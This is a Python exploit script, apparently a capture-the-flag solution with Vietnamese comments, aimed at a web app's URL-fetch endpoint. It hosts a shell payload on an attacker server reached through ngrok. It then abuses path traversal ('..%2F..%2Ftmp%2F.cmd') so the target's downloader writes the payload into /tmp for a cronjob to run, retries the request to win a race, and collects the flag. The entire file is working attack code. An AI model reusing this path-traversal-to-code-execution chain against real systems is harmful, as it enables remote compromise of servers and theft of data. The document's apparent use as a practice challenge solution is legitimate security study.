import socket
import threading
import time
import requests

TARGET_URL = "http://46.225.117.62:30018"  
NGROK_URL = "https://797a-115-72-176-117.ngrok-free.app" 
ATTACKER_PORT = 8000

PAYLOAD = b"#!/bin/sh\n/readFlag > /app/files/flag.txt\n"

def start_raw_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', ATTACKER_PORT))
    s.listen(10)
    print(f"[*] Raw Server tối ưu tốc độ đang lắng nghe tại {ATTACKER_PORT}...")
    
    while True:
        try:
            conn, addr = s.accept()
            data = conn.recv(1024)
            if not data:
                conn.close()
                continue
            
            # Gửi Header và Body trong CÙNG MỘT gói tin TCP (chống trễ phân mảnh)
            response = (
                b"HTTP/1.0 200 OK\r\n"
                b"Content-Type: text/plain\r\n"
                b"Connection: close\r\n"
                b"\r\n"
                + PAYLOAD
            )
            conn.sendall(response)
            conn.close()
        except Exception:
            pass

def run_exploit():
    threading.Thread(target=start_raw_server, daemon=True).start()
    time.sleep(1) 

    # Vector Path Traversal chuẩn (Decode 1 lần)
    malicious_filename = "..%2F..%2Ftmp%2F.cmd"
    fetch_url = f"{NGROK_URL}/{malicious_filename}"

    print("[*] Bắt đầu chuỗi Spam Race Condition (10 lần)...")
    
    for i in range(1, 11):
        print(f"[-] Lần thử {i}/10: Ép Axel tải payload...")
        try:
            # Set timeout thấp để nã request liên tục
            requests.post(f"{TARGET_URL}/fetch", data={"url": fetch_url}, timeout=2)
        except requests.exceptions.RequestException:
            pass
        
        # Chờ cronjob trên server quét 
        time.sleep(1)

        # Kiểm tra xem cờ đã rớt ra chưa
        try:
            flag_res = requests.get(f"{TARGET_URL}/download/flag.txt")
            if flag_res.status_code == 200:
                print(flag_res.text.strip())
                return
        except Exception:
            pass
            
    print("[-] Vẫn xịt! Mạng Ngrok đang bị delay quá nặng. Ông chạy lại lệnh thêm 1 lần nữa là ăn!")

if __name__ == "__main__":
    run_exploit()